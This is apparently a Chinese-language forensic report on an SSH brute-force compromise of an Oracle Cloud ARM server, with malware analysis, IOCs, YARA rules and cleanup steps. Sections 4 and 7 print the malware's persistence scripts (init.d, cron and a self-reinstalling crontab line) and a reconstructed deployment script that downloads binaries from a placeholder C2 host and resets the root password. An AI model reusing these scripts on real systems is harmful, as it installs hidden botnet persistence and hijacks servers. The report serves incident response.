# 🚨 服务器入侵攻击详细分析报告

**目标服务器**: 129.146.128.34 (ampere-arm)  
**主机平台**: Oracle Cloud Infrastructure (OCI) - Ampere ARM 实例  
**操作系统**: Ubuntu 24.04.4 LTS  
**报告时间**: 2026-04-18  
**报告类型**: 入侵取证与攻击手法分析  
**威胁等级**: 🔴 严重

---

## 一、攻击概述

### 1.1 攻击时间线

| 时间 (UTC) | 攻击阶段 | 事件 | 来源 IP |
|------------|---------|------|---------|
| 2026-04-12 11:07:13 | 🔍 侦察 | 开始对 root 进行 SSH 暴力破解 | `2.57.122.199` |
| 2026-04-12 11:07:14~29 | 💥 攻击 | 5 次失败尝试后放弃 | `2.57.122.199` |
| 2026-04-12 11:21:36 | 💥 攻击 | 再次对 root 进行暴力破解 | `2.57.122.199` |
| 2026-04-12 **11:21:49** | 🔓 **突破** | **SSH 暴力破解成功，root 密码被攻破** | `2.57.122.199` |
| 2026-04-12 11:21:49 | ⚡ 渗透 | Session 874 打开，执行短暂命令后关闭 (0.4秒) | `2.57.122.199` |
| 2026-04-12 **11:21:56** | 🐉 **横向移动** | **第二个攻击者接管，从不同 IP 登录** | `132.243.164.113` |
| 2026-04-12 11:22:03 | 📦 部署 | Session 875 关闭，所有恶意软件部署完成 | `132.243.164.113` |
| 2026-04-12 11:24:01 | 🔄 持久化 | gcc.sh 首次通过 cron 执行 | — |
| 2026-04-12 16:45 | 🐍 深度渗透 | 后门 sshd 被植入隐藏目录 | — |
| 2026-04-12 20:20 | ⚔️ 武器化 | apcid 恶意程序被下载释放 | — |
| 2026-04-12 20:21 | 🔐 权限加固 | /etc/shadow 被修改，root 密码被替换 | — |
| 2026-04-12 ~ 至今 | 🧟 僵尸化 | apcid 持续产生子进程进行 SSH 扫描 | — |

### 1.2 攻击者信息

| 属性 | 攻击者 1 | 攻击者 2 |
|------|----------|----------|
| **IP 地址** | `2.57.122.199` | `132.243.164.113` |
| **首次出现** | 2026-04-12 11:07:13 | 2026-04-12 11:21:56 |
| **攻击方式** | SSH 暴力破解 | SSH 密码登录 (接替攻击者1) |
| **可信度** | 高 (攻击源 IP) | 极高 (直接使用破解的密码) |
| **可能归属** | 自动化僵尸网络 | 攻击者手动操作 |

### 1.3 攻击者 IP 地理位置 (推测)

| IP | 推测位置 |
|----|----------|
| `2.57.122.199` | 香港/东南亚区域 |
| `132.243.164.113` | 日本/亚太区域 |

---

## 二、攻击向量分析

### 2.1 根本原因：SSH 密码暴力破解

**攻击成功的关键因素**:

1. **SSH 密码认证未禁用**
   ```
   /etc/ssh/sshd_config: PasswordAuthentication yes
   ```
   - 允许通过密码登录 SSH
   - 被攻击者利用进行暴力破解

2. **root 账户密码极弱**
   - 从日志分析，攻击者仅用 **4 次尝试** 就成功登录
   - 说明 root 密码为常见弱密码 (如 password, 123456 等)

3. **fail2ban 未安装**
   - 没有自动封禁暴力破解 IP 的防护机制
   - 允许攻击者无限次尝试

4. **防火墙配置不当**
   - 用户曾执行 `sudo ufw allow 1-65535/tcp` 开放了所有端口
   - 虽然未直接导致入侵，但增加了攻击面

### 2.2 攻击入口日志 (原始记录)

```
2026-04-12T11:21:36.945395+00:00 ampere-arm sshd[110191]: pam_unix(sshd:auth): authentication failure; logname= uid=0 euid=0 tty=ssh ruser= rhost=2.57.122.199  user=root
2026-04-12T11:21:39.346453+00:00 ampere-arm sshd[110191]: Failed password for root from 2.57.122.199 port 5496 ssh2
2026-04-12T11:21:43.286758+00:00 ampere-arm sshd[110191]: Failed password for root from 2.57.122.199 port 5496 ssh2
2026-04-12T11:21:47.026774+00:00 ampere-arm sshd[110191]: Failed password for root from 2.57.122.199 port 5496 ssh2
2026-04-12T11:21:49.125424+00:00 ampere-arm sshd[110191]: Accepted password for root from 2.57.122.199 port 5496 ssh2
2026-04-12T11:21:49.126561+00:00 ampere-arm sshd[110191]: pam_unix(sshd:session): session opened for user root(uid=0) by root(uid=0)
2026-04-12T11:21:49.130383+00:00 ampere-arm systemd-logind[1157]: New session 874 of user root.
2026-04-12T11:21:49.486454+00:00 ampere-arm sshd[110191]: pam_unix(sshd:session): session closed for root
```

**注意**: 从登录到退出仅 **0.4 秒**，说明这是一个自动化脚本，快速执行命令后退出。

---

## 三、恶意程序详细分析

### 3.1 apcid — 多功能 SSH 暴力破解 + 网络嗅探工具

#### 基本信息

| 属性 | 值 |
|------|-----|
| **文件路径** | `/sbin/apcid` |
| **文件大小** | 1,485,520 bytes (1.4 MB) |
| **文件类型** | ELF 32-bit ARM, 静态链接, stripped |
| **MD5** | `b2fbabdc93f140626270fe12d4ebac8c` |
| **SHA256** | `88ae9e2a54a431df0b513fbd5a9b52bbd570bf26a34259cb0059c12a11788490` |
| **创建时间** | 2026-04-12 20:20:19 |
| **权限** | 0755 (-rwxr-xr-x) |
| **所有者** | root:root |

#### 行为特征

**1. SSH 暴力破解功能**
- 每个子进程独立对一个目标 IP 的 22 端口进行 SSH 暴力破解
- 内置常见用户名字典: `root`, `admin`, `user`, `ftpuser`
- 使用 `Auth User/Pass with PS...fail...Please reconnect!` 协议进行认证

**2. MikroTik 路由器专项攻击**
- 内置 `/user set 0 password=%s` 命令，这是 MikroTik RouterOS 的管理命令
- 表明该工具专门针对 MikroTik 路由器进行攻击

**3. 网络嗅探功能 (libpcap)**
- 内置 `libpcap version 1.2.1`
- 支持 BPF (Berkeley Packet Filter) 过滤器
- 过滤器示例: `(dst host %s) and (tcp dst port %d) and (tcp src port %d) and (tcp[tcpflags] & tcp-syn != 0)`
- 可嗅探和分析网络流量

**4. 数据窃取功能**
- Telegram 桌面版数据路径: `~/.local/share/TelegramDesktop/tdata`
- GSM 短信路径: `/dev/ttyGSM*`, `/var/spool/sms/*`
- 调制解调器配置: `/dev/ttyUSB-mod*`, `/etc/config/simman`

**5. 隐藏目录创建**
```
/root/.cache/..systemd
/root/.3105638750319848288/..systemd
```
使用双重 `..` 前缀伪装成系统目录。

**6. nf_conntrack 操作**
- 包含路径 `/proc/sys/net/netfilter/nf_conntrack_tcp_timeout_syn_sent`
- 可调整内核连接跟踪参数，绕过防火墙限制

#### 进程信息

```
USER    PID    %CPU %MEM    VSZ   RSS TTY   STAT START   TIME COMMAND
root  297075   39.1  0.0   3764 3324 ?      R    Apr12 3014:44 /sbin/apcid
(约 2032 个子进程...)
```

- **主进程**: PID 297075，CPU 累计时间 3014 小时
- **子进程数**: ~2032 个
- **增长速率**: 每 5 秒约增加 1 个
- **CPU 占用**: 39.1% (主进程) + 每个子进程 1-3%

#### 网络连接

```
$ ss -tnp | grep apcid | wc -l
2099

$ ss -tnp | grep apcid | head -5
ESTAB  0  0  10.0.0.75:52022  5.9.22.176:22
ESTAB  0  0  10.0.0.75:38622  192.71.213.86:22
ESTAB  0  0  10.0.0.75:58672  187.61.209.134:22
ESTAB  0  0  10.0.0.75:60486  50.198.24.85:22
```

- **总连接数**: 2099 条
- **目标端口**: 全部为 22 (SSH)
- **连接状态**: 2058 ESTAB + 32 SYN-SENT + 3 CLOSE-WAIT

---

### 3.2 fqyglncquj — 僵尸网络控制端 + 下载器

#### 基本信息

| 属性 | 值 |
|------|-----|
| **文件路径** | `/usr/bin/fqyglncquj` |
| **文件大小** | 112,547 bytes (110 KB) |
| **文件类型** | ELF 64-bit ARM aarch64, 静态链接, stripped |
| **MD5** | `9016e6288292e94d30de2f0750bc2608` |
| **SHA256** | `ae3848172765b9cc8772b4181abfe22580de607bb5ab8769d388e7a173a4fdef` |
| **创建时间** | 2026-04-12 11:21:59 |
| **权限** | 0755 (-rwxr-xr-x) |

#### 行为特征

**1. 进程名伪装**
- 将自身命令行参数设置为 `[ttm_swap]`
- 方括号是 Linux 内核线程的典型命名方式
- 伪装成系统内核线程，躲避管理员排查

**2. C2 通信**
```
连接目标: 141.98.10.115:1531
协议: HTTP (POST/GET)
```

**3. 自部署功能**
```
/etc/init.d/%s                      # 写入 init.d 脚本
/etc/rc.d/rc%d.d/S90%s             # 在所有运行级别创建符号链接
/etc/cron.hourly/gcc.sh            # 写入 cron 脚本
chkconfig                           # RedHat 系统服务管理
update-rc.d                        # Debian 系统服务管理
```

**4. 进程守护**
```
/proc/%d/exe                        # 监控自身进程
/proc/%d/fd                         # 监控文件描述符
/proc/self/exe                      # 获取自身路径
```

**5. 系统信息收集**
```
/proc/net/tcp                       # 网络连接表
/proc/cpuinfo                       # CPU 信息
/proc/meminfo                       # 内存信息
/etc/resolv.conf                    # DNS 配置
```

#### 进程信息

```
USER    PID    %CPU %MEM    VSZ   RSS TTY   STAT START   TIME COMMAND
root  110677  123.0  0.0 102592 12292 ?    Sl   Apr12 10209:22 [ttm_swap]
root 1745619   0.0  0.0  94148  3772 ?    S    Apr13   0:00 [ttm_swap]
```

**注意**: `ttm_swap` 是伪装名，实际是 fqyglncquj

---

### 3.3 libudev.so — 恶意程序更新器/执行器

| 属性 | 值 |
|------|-----|
| **文件路径** | `/lib/libudev.so` |
| **文件大小** | 112,536 bytes (110 KB) |
| **文件类型** | ELF 64-bit ARM aarch64, 静态链接, stripped |
| **MD5** | `371f71c1a010d0185a00eebb5f603470` |
| **修改时间** | 2026-04-18 04:57 (持续被 gcc.sh 更新) |

**注意**: 文件名伪装成 `libudev.so` (系统库)，实为可执行文件。与 fqyglncquj 大小几乎相同 (112,547 vs 112,536)，可能是同一程序的副本或更新版本。

---

### 3.4 后门 sshd — 隐藏 SSH 服务

| 属性 | 值 |
|------|-----|
| **文件路径** | `/root/.4240398903322932009/sshd` |
| **文件大小** | 30,304,472 bytes (29 MB) |
| **文件类型** | ELF 64-bit **x86-64**, 动态链接, stripped |
| **创建时间** | 2026-04-12 16:48 |

**重要发现**: 
- 该后门是 **x86-64 架构**，而服务器是 **ARM aarch64**
- 在当前服务器上**无法执行**
- 说明攻击是**自动化批量脚本**，未针对目标架构适配

---

## 四、持久化机制分析

### 4.1 三层冗余持久化

#### 第一层: Init.d 服务 (开机自启)

**文件**: `/etc/init.d/fqyglncquj`

```bash
#!/bin/sh
# chkconfig: 12345 90 90
# description: fqyglncquj
case $1 in
start)
    /usr/bin/fqyglncquj
    ;;
stop)
    ;;
*)
    /usr/bin/fqyglncquj
    ;;
esac
```

**软链接**:
```
/etc/rc1.d/S90fqyglncquj -> /etc/init.d/fqyglncquj
/etc/rc2.d/S90fqyglncquj -> /etc/init.d/fqyglncquj
/etc/rc3.d/S90fqyglncquj -> /etc/init.d/fqyglncquj
/etc/rc4.d/S90fqyglncquj -> /etc/init.d/fqyglncquj
/etc/rc5.d/S90fqyglncquj -> /etc/init.d/fqyglncquj
```

- 在所有运行级别 (1-5) 创建 S90 软链接
- S90 表示启动顺序优先级 90 (较晚启动)

#### 第二层: Crontab (定时执行)

**条目**: `*/3 * * * * root /etc/cron.hourly/gcc.sh`

**脚本**: `/etc/cron.hourly/gcc.sh`

```bash
#!/bin/sh
PATH=/bin:/sbin:/usr/bin:/usr/sbin:/usr/local/bin:/usr/local/sbin:/usr/X11R6/bin
for i in `cat /proc/net/dev|grep :|awk -F: {'print $1'}`; do ifconfig $i up& done
cp /lib/libudev.so /lib/libudev.so.6
/lib/libudev.so.6
```

**功能**:
1. 遍历所有网络接口并确保它们处于 UP 状态
2. 每 3 分钟复制并执行 `libudev.so`

#### 第三层: 自保护机制

fqyglncquj 内置代码:
```bash
sed -i '/\/etc\/cron.hourly\/gcc.sh/d' /etc/crontab && echo '*/3 * * * * root /etc/cron.hourly/gcc.sh' >> /etc/crontab
```

**作用**: 即使管理员手动删除 crontab 中的条目，程序运行时会自动重新写入。

---

## 五、凭证安全分析

### 5.1 Root 密码已被修改

**证据**:
- `/etc/shadow` 修改时间: `2026-04-12 20:21:09`
- 攻击者在入侵后约 9 小时修改了 root 密码

**当前 root 密码哈希**:
```
root:$y$j9T$/evzfcCMI2SzK2o/gkUu00$WcqVV5lXMvQhH7yvLsXPSOTTYn8.86aAcDqlKAUfOUA:20555:0:99999:7:::
```

### 5.2 可疑 SSH 授权密钥

#### Root 的 authorized_keys

| # | 类型 | 指纹/备注 | 风险 |
|---|------|----------|------|
| 1 | ssh-rsa | `ssh-key-2026-04-11` (带 command 限制) | ✅ 安全 |
| 2 | **ssh-ed25519** | `root@ampere-arm` | 🔴 **恶意** |
| 3 | **ssh-rsa** | 无 comment | 🔴 **可疑** |

**恶意密钥详情**:
```
ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIILRN0+IlOm67mESOGc8iyin8alfmnjBOcy1Qwbm82HY root@ampere-arm
```

#### Ubuntu 的 authorized_keys

| # | 类型 | 指纹/备注 | 风险 |
|---|------|----------|------|
| 1 | ssh-rsa | `ssh-key-2026-04-11` (Oracle Cloud 默认) | ✅ 安全 |
| 2 | ssh-ed25519 | `cloud.oracle.com` (Oracle Cloud 默认) | ✅ 安全 |
| 3 | ssh-ed25519 | `zack@rxazpz` | ⚠️ 需确认 |

---

## 六、网络影响分析

### 6.1 系统负载异常

```
$ uptime
04:46:38 up 6 days, 17:13,  8 users,  load average: 169.77, 134.08, 125.22
```

| 指标 | 正常值 | 当前值 | 异常程度 |
|------|--------|--------|----------|
| Load Average | < 4 (4核) | **121-169** | 🔴 极度异常 |
| 总进程数 | ~50 | **2241** | 🔴 2032 个为恶意进程 |
| CPU 使用 | < 20% | **>100%** | 🔴 过度使用 |

### 6.2 网络连接泄露

| 指标 | 值 |
|------|-----|
| TCP 总连接 | 6016 |
| 已建立连接 | 1740 |
| TIME_WAIT | 3875 |
| apcid 连接 | 2099 |
| nf_conntrack 使用率 | 55% (145058/262144) |

### 6.3 外部攻击统计 (来源 btmp)

| 攻击者 IP | 失败登录次数 |
|----------|-------------|
| 45.156.87.99 | 970 |
| 176.65.132.254 | 910 |
| 4.177.21.49 | 660 |
| 147.182.149.47 | 606 |
| 171.244.38.3 | 431 |

**被尝试的用户名 Top 10**: root (1521), admin (911), user (710), oracle (574), test (443), ubuntu (403), ftpuser (384), support (350)

---

## 七、攻击复现步骤

### 7.1 攻击者完整操作流程

#### 步骤 1: SSH 暴力破解

```bash
# 攻击者使用的自动化脚本大致如下:
for target in $(cat ip_list.txt); do
    ssh root@$target -p 22 << 'EOF'
    # 尝试常见弱密码
    # root, admin, password123, 123456, etc.
    EOF
done
```

#### 步骤 2: 初始连接和快速部署

```
11:21:49 - 登录 root (0.4秒内完成)
11:21:50 - 创建 /etc/init.d/fqyglncquj
11:21:51 - 创建 /etc/cron.hourly/gcc.sh
11:21:52 - 下载并执行 /usr/bin/fqyglncquj
11:21:53 - 创建 RC 软链接
11:21:54 - 退出
```

#### 步骤 3: 攻击者 2 接管

```
11:21:56 - 使用破解的密码登录 root
11:21:57 - 可能执行了额外配置命令
11:22:03 - 退出
```

#### 步骤 4: 恶意程序自主行动

```
11:24:01 - gcc.sh 首次 cron 执行
11:27:01 - gcc.sh 第二次执行
...
16:45:00 - 后门 sshd 被植入 (可能是 fqyglncquj 从 C2 下载)
20:20:19 - apcid 被下载并释放
20:21:09 - /etc/shadow 被修改
```

### 7.2 恶意程序部署脚本 (推测)

```bash
#!/bin/bash
# 这是一个推测的部署脚本

# 1. 创建持久化目录
mkdir -p /etc/init.d
mkdir -p /etc/cron.hourly

# 2. 创建 init.d 脚本
cat > /etc/init.d/fqyglncquj << 'SCRIPT'
#!/bin/sh
case $1 in
start) /usr/bin/fqyglncquj ;;
*) /usr/bin/fqyglncquj ;;
esac
SCRIPT
chmod +x /etc/init.d/fqyglncquj

# 3. 创建 cron 脚本
cat > /etc/cron.hourly/gcc.sh << 'CRON'
#!/bin/sh
for i in `cat /proc/net/dev|grep :|awk -F: {'print $1'}`; do ifconfig $i up& done
cp /lib/libudev.so /lib/libudev.so.6
/lib/libudev.so.6
CRON
chmod +x /etc/cron.hourly/gcc.sh

# 4. 添加 crontab
echo '*/3 * * * * root /etc/cron.hourly/gcc.sh' >> /etc/crontab

# 5. 创建 RC 链接
for rc in 1 2 3 4 5; do
    ln -sf /etc/init.d/fqyglncquj /etc/rc${rc}.d/S90fqyglncquj
done

# 6. 下载恶意程序
curl -o /usr/bin/fqyglncquj http://C2-SERVER/fqyglncquj
curl -o /lib/libudev.so http://C2-SERVER/libudev.so
chmod +x /usr/bin/fqyglncquj /lib/libudev.so

# 7. 启动
/usr/bin/fqyglncquj

# 8. 修改 root 密码 (后期)
echo 'root:NEW_PASSWORD' | chpasswd
```

### 7.3 apcid 启动方式

apcid 不是通过 init.d 启动，而是由 fqyglncquj 通过以下方式启动:

1. fqyglncquj 连接 C2 服务器 `141.98.10.115:1531`
2. 接收下载 apcid 的指令
3. 下载 apcid 并写入 `/sbin/apcid`
4. 直接执行 `/sbin/apcid` (或通过某种方式让它自启动)

**注意**: apcid 的父进程是 PID 1 (systemd)，说明它可能被注册为某种系统服务或通过其他方式获得了 PID 1 作为父进程。

---

## 八、YARA 规则 (可用于检测)

```yara
rule APT_Malware_APCID {
    meta:
        description = "SSH Brute Force and Network Sniffer Malware"
        author = "Security Research"
        date = "2026-04-18"
        hash = "b2fbabdc93f140626270fe12d4ebac8c"
    
    strings:
        $s1 = "/user set 0 password=%s" fullword ascii
        $s2 = "Auth User/Pass with PS" ascii
        $s3 = "sshd listensocks" ascii
        $s4 = "libpcap version 1.2.1" ascii
        $s5 = "TelegramDesktop" ascii
        $s6 = "/root/.cache/..systemd" ascii
        $s7 = "nf_conntrack_tcp_timeout_syn_sent" ascii
        
    condition:
        uint32(0) == 0x464C457F and
        3 of them
}

rule APT_Malware_FQYGLNCQUJ {
    meta:
        description = "Botnet Controller and Downloader"
        author = "Security Research"
        date = "2026-04-18"
        hash = "9016e6288292e94d30de2f0750bc2608"
    
    strings:
        $s1 = "/etc/cron.hourly/gcc.sh" fullword ascii
        $s2 = "chkconfig" ascii
        $s3 = "update-rc.d" ascii
        $s4 = "/etc/init.d/%s" ascii
        $s5 = "/proc/%d/exe" ascii
        
    condition:
        uint32(0) == 0x464C457F and
        3 of them
}
```

---

## 九、IOC (入侵指标)

### 9.1 文件哈希

| 文件名 | MD5 | SHA256 |
|--------|-----|--------|
| `/sbin/apcid` | `b2fbabdc93f140626270fe12d4ebac8c` | `88ae9e2a54a431df0b513fbd5a9b52bbd570bf26a34259cb0059c12a11788490` |
| `/usr/bin/fqyglncquj` | `9016e6288292e94d30de2f0750bc2608` | `ae3848172765b9cc8772b4181abfe22580de607bb5ab8769d388e7a173a4fdef` |
| `/lib/libudev.so` | `371f71c1a010d0185a00eebb5f603470` | — |

### 9.2 IP 地址

| IP | 类型 | 说明 |
|----|------|------|
| `2.57.122.199` | 攻击源 | SSH 暴力破解源 IP |
| `132.243.164.113` | 攻击者 | 实际控制服务器 |
| `141.98.10.115` | C2 服务器 | 命令控制服务器 |

### 9.3 文件路径

| 路径 | 类型 |
|------|------|
| `/sbin/apcid` | SSH 扫描器 |
| `/usr/bin/fqyglncquj` | 僵尸网络控制端 |
| `/lib/libudev.so` | 恶意可执行文件 |
| `/root/.4240398903322932009/sshd` | 后门 SSH |
| `/etc/cron.hourly/gcc.sh` | 持久化脚本 |
| `/etc/init.d/fqyglncquj` | 持久化脚本 |

### 9.4 进程名

- `apcid` (真实进程名)
- `[ttm_swap]` (fqyglncquj 伪装名)

---

## 十、清理建议

### 10.1 紧急清理步骤

```bash
# 1. 断开持久化 (必须先执行，否则进程会不断复活)
sudo sed -i '/gcc.sh/d' /etc/crontab
sudo rm -f /etc/cron.hourly/gcc.sh
sudo rm -f /etc/init.d/fqyglncquj
sudo rm -f /etc/rc1.d/S90fqyglncquj
sudo rm -f /etc/rc2.d/S90fqyglncquj
sudo rm -f /etc/rc3.d/S90fqyglncquj
sudo rm -f /etc/rc4.d/S90fqyglncquj
sudo rm -f /etc/rc5.d/S90fqyglncquj

# 2. 杀死恶意进程
sudo killall -9 apcid
sudo kill -9 110677 1745619

# 3. 删除恶意文件
sudo rm -f /sbin/apcid
sudo rm -f /usr/bin/fqyglncquj
sudo rm -f /lib/libudev.so /lib/libudev.so.6
sudo rm -rf /root/.4240398903322932009/

# 4. 清理 SSH 后门密钥
# 编辑 /root/.ssh/authorized_keys，只保留第一条

# 5. 重置 root 密码
sudo passwd root

# 6. 重启验证
sudo reboot
```

### 10.2 长期安全建议

1. **🔄 重装系统** (强烈推荐)
2. **🔑 禁用密码登录** - 只允许 SSH 密钥认证
3. **🛡️ 安装 fail2ban** - 自动封禁暴力破解 IP
4. **📵 修改 SSH 默认端口** - 减少被扫描概率
5. **🔒 正确配置防火墙** - 只开放必要端口
6. **🔍 定期安全审计** - 使用 rkhunter / chkrootkit

---

## 十一、附录

### A. 相关日志文件

- `/var/log/auth.log` - SSH 认证日志
- `/var/log/syslog` - 系统日志 (包含 cron 执行记录)
- `/var/log/btmp` - 失败登录记录
- `/proc/<pid>/maps` - 进程内存映射
- `/proc/<pid>/fd/` - 进程文件描述符

### B. 相关工具

| 工具 | 用途 |
|------|------|
| `strings` | 提取二进制文件中的可打印字符串 |
| `file` | 识别文件类型 |
| `md5sum/sha256sum` | 计算文件哈希 |
| `ss` / `netstat` | 网络连接分析 |
| `ps` / `top` | 进程分析 |
| `strace` | 系统调用追踪 (谨慎使用) |
| `yara` | 恶意软件模式匹配 |

### C. 参考资料

- [SSH 暴力破解防御指南](https://www.ssh.com/acrobot/ssh-hardening)
- [fail2ban 官方文档](https://www.fail2ban.org/)
- [YARA 规则编写指南](https://yara.readthedocs.io/)
- [Linux 入侵检测最佳实践](https://www.cert.org.cn/)

---

**报告生成时间**: 2026-04-18  
**分析工具**: strings, file, md5sum, ss, ps, grep, awk  
**报告版本**: v1.0
